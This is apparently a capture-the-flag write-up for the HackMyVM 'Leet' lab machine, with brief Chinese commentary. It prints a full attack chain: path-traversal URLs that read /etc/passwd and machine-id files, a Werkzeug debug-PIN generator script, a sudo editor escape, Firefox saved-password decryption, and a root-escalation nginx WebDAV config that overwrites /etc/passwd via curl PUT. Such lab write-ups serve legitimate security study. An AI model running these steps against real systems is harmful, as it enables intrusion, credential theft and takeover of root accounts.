---
date: 2025-04-08T20:16:26+08:00
title : 'HackMyVM-Leet'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.31.112 -p 22,7777 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-08 08:15 EDT
Nmap scan report for leet (192.168.31.112)
Host is up (0.0010s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
| ssh-hostkey:
|   256 e1:5d:7c:b7:07:92:17:dc:46:76:7d:be:a9:50:43:d2 (ECDSA)
|_  256 a0:f3:b3:86:93:f5:58:82:88:dd:e5:10:db:35:de:62 (ED25519)
7777/tcp open  http    Werkzeug httpd 3.0.1 (Python 3.11.2)
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
|_http-server-header: Werkzeug/3.0.1 Python/3.11.2
MAC Address: 08:00:27:A7:2D:4C (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 18.48 seconds
```

flask 框架开启了调试模式

```text
$ gobuster dir -u http://192.168.31.112:7777/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -b 401,403,404,500 -x php,html,zip
/console              (Status: 200) [Size: 1563]



$ wget http://192.168.31.112:7777/download?filename=../../../../../../etc/passwd -O passwd
--2025-04-08 08:21:58--  http://192.168.31.112:7777/download?filename=../../../../../../etc/passwd
```

正在连接 192.168.31.112:7777... 已连接。

已发出 HTTP 请求，正在等待回应... 200 OK

长度：1217 (1.2K) [application/octet-stream]

正在保存至: “passwd”

```text
passwd                                  100%[=============================================================================>]   1.19K  --.-KB/s  用时 0.001s
```

2025-04-08 08:21:58 (2.22 MB/s) - 已保存 “passwd” [1217/1217])

```text
$ cat passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
systemd-timesync:x:997:997:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:100:107::/nonexistent:/usr/sbin/nologin
avahi-autoipd:x:101:109:Avahi autoip daemon,,,:/var/lib/avahi-autoipd:/usr/sbin/nologin
sshd:x:102:65534::/run/sshd:/usr/sbin/nologin
riva:x:1000:1000:,,,:/home/riva:/bin/bash
```

这个 PIN 是可以计算出来的

```text
get_pin.py
import hashlib
from itertools import chain

probably_public_bits = [
    'riva',
    'flask.app',
    'Flask',
    '/opt/project/venv/lib/python3.11/site-packages/flask/app.py'
]

private_bits = [
    '8796758289740',
    '0::/system.slice/flaskapp.service'
]

h = hashlib.sha1() # or hashlib.md5()
for bit in chain(probably_public_bits, private_bits):
    if not bit:
        continue
    if isinstance(bit, str):
        bit = bit.encode('utf-8')
    h.update(bit)
h.update(b'cookiesalt')
#h.update(b'shittysalt')

cookie_name = '__wzd' + h.hexdigest()[:20]

num = None
if num is None:
    h.update(b'pinsalt')
    num = ('%09d' % int(h.hexdigest(), 16))[:9]

rv =None
if rv is None:
    for group_size in 5, 4, 3:
        if len(num) % group_size == 0:
            rv = '-'.join(num[x:x + group_size].rjust(group_size, '0')
                          for x in range(0, len(num), group_size))
            break
    else:
        rv = num

print(rv)
```

可以通过这个页面获得一个路径

```text
/opt/project/venv/lib/python3.11/site-packages/flask/app.py
```

我们需要这三个文件

```text
/etc/machine-id
/proc/sys/kernel/random/boot_id
/proc/self/cgroup

http://leet.hmv:7777/download?filename=../../../../../../etc/machine-id
http://leet.hmv:7777/download?filename=../../../../../../proc/sys/kernel/random/boot_id
http://leet.hmv:7777/download?filename=../../../../../../proc/self/cgroup

$ cat machine-id boot_id\(12\) cgroup\(25\)
f6791f240ce6407ea271e86b78ac3bdb
72356dea-9de6-49f2-91c1-33f5fad43c22
0::/system.slice/flaskapp.service
```

用浏览器多下一下 boot_id 不一样，其余的一样

```text
get_id.py
machine_id = b""
for filename in "machine-id", "boot_id":
    try:
        with open(filename, "rb") as f:
            value = f.readline().strip()
    except OSError:
        continue

    if value:
        machine_id += value
        break
try:
    with open("cgroup", "rb") as f:
        machine_id += f.readline().strip().rpartition(b"/")[2]
except OSError:
    pass

print(machine_id)

$ python get_id.py
b'f6791f240ce6407ea271e86b78ac3bdbflaskapp.service'

MAC Address: 08:00:27:A7:2D:4C (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

$ python -c 'print(0x080027A72D4C)'
8796758289740
```

最后的文件里

```text
probably_public_bits = [
    'www-data',
    'flask.app',
    'Flask',
    '/opt/project/venv/lib/python3.11/site-packages/flask/app.py'
]

private_bits = [
    '8796758289740',
    'f6791f240ce6407ea271e86b78ac3bdbflaskapp.service'
]

$ python get_pin.py
116-468-784


(remote) www-data@leet.hmv:/opt/project$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

(remote) www-data@leet.hmv:/opt/project$ sudo -l
Matching Defaults entries for www-data on leet:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User www-data may run the following commands on leet:
    (riva) NOPASSWD: /usr/bin/micro

(remote) www-data@leet.hmv:/var/www/html$ sudo -u riva /usr/bin/micro
ctrl+b
$ /bin/bash
riva@leet:/var/www/html$

(remote) www-data@leet.hmv:/opt/project$ sudo -u riva /usr/bin/micro
<CTRL> + <B>
$ /bin/bash

riva@leet:/opt/project$ id
uid=1000(riva) gid=1000(riva) groups=1000(riva),100(users)

riva@leet:~$ cat user.txt
3a5cf7b35876169c280229c213ed63c1

riva@leet:~$ ls -la
total 40
drwxr-xr-x 6 riva riva 4096 Feb 14  2024 .
drwxr-xr-x 3 root root 4096 Feb 14  2024 ..
lrwxrwxrwx 1 riva riva    9 Feb 11  2024 .bash_history -> /dev/null
-rw-r--r-- 1 riva riva  220 Feb 14  2024 .bash_logout
-rw-r--r-- 1 riva riva 3526 Feb 14  2024 .bashrc
drwxr-xr-x 3 riva riva 4096 Feb 14  2024 .config
drwxr-xr-x 3 riva riva 4096 Feb 14  2024 .local
drwx------ 4 riva riva 4096 Feb 14  2024 .mozilla
-rw-r--r-- 1 riva riva  807 Feb 14  2024 .profile
drwx------ 2 riva riva 4096 Apr  8 14:57 .ssh
-rwx------ 1 riva riva   33 Feb 14  2024 user.txt

riva@leet:~$ python3 firefox_decrypt.py
Select the Mozilla profile you wish to decrypt
1 -> zbznfk37.default
2 -> guu30cui.default-esr
2

Website:   chrome://FirefoxAccounts
Username: '1db9561103ca4adc9afa6357c0a0b554'
Password: '{"version":1,"accountData":{"scopedKeys":{"https://identity.mozilla.com/apps/oldsync":{"kid":"1603273389635-IxsZ6HpGK9fL9tUfdcBqwA","k":"Q8lFF-E91kvogabSQ2yjKj7k2JHX30UDeHEriaxaCY5slUVmtQvP-e3is5GxBiUKkG3g4dQLbFRsVOYeMkjNpg","kty":"oct"},"sync:addon_storage":{"kid":"1603273389635-Ng9dJrdpVFqEoBs-R3LaTMKTiSWhWypqfmg9MJDby4U","k":"L8MGJk3tWVlmN9Sm-MmdauxuQ38fIl--NziTjg_AmjO51_-vHo70OELMwif8kqn2zE3Yqg30BLw1ndNplRzGCA","kty":"oct"}},"kSync":"43c94517e13dd64be881a6d2436ca32a3ee4d891d7df450378712b89ac5a098e6c954566b50bcff9ede2b391b106250a906de0e1d40b6c546c54e61e3248cda6","kXCS":"231b19e87a462bd7cbf6d51f75c06ac0","kExtSync":"2fc306264ded59596637d4a6f8c99d6aec6e437f1f225fbe3738938e0fc09a33b9d7ffaf1e8ef43842ccc227fc92a9f6cc4dd8aa0df404bc359dd369951cc608","kExtKbHash":"360f5d26b769545a84a01b3e4772da4cc2938925a15b2a6a7e683d3090dbcb85"}}'

Website:   http://leet.hmv
Username: 'riva'
Password: 'PGH$2r0co3L5QL'

Website:   https://hackmyvm.eu
Username: 'riva'
Password: 'lovelove80'

riva@leet:~$ sudo -l
[sudo] password for riva:
Matching Defaults entries for riva on leet:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User riva may run the following commands on leet:
    (root) /usr/sbin/nginx

riva@leet:~$ cat /tmp/nginx.conf
user root;
worker_processes auto;

events {
    worker_connections 1024;
}

http {
    include       /etc/nginx/mime.types;
    default_type  application/octet-stream;
    sendfile      on;
    client_max_body_size 100M;

    server {
        listen 80;
        server_name localhost;
        root /etc;
        autoindex on;

        location / {
            dav_methods PUT DELETE MKCOL COPY MOVE;
            create_full_put_path on;
            dav_access group:rw all:r;
            allow all;
        }
    }
}

riva@leet:~$ sudo nginx -c /tmp/nginx.conf

$ cat passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
systemd-timesync:x:997:997:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:100:107::/nonexistent:/usr/sbin/nologin
avahi-autoipd:x:101:109:Avahi autoip daemon,,,:/var/lib/avahi-autoipd:/usr/sbin/nologin
sshd:x:102:65534::/run/sshd:/usr/sbin/nologin
riva:x:1000:1000:,,,:/home/riva:/bin/bash
hacker:$1$DhMw2ANK$s0Iu1RQPCyn8jbR7asAjl0:0:0:hack,,,:/root:/bin/bash

$ curl -X PUT --data-binary @passwd http://leet.hmv/passwd

riva@leet:~$ su hacker
Password: 111111
root@leet:~# cat r007_fl46.7x7
ca169772acb099a02ebab8da1d9070ea
```
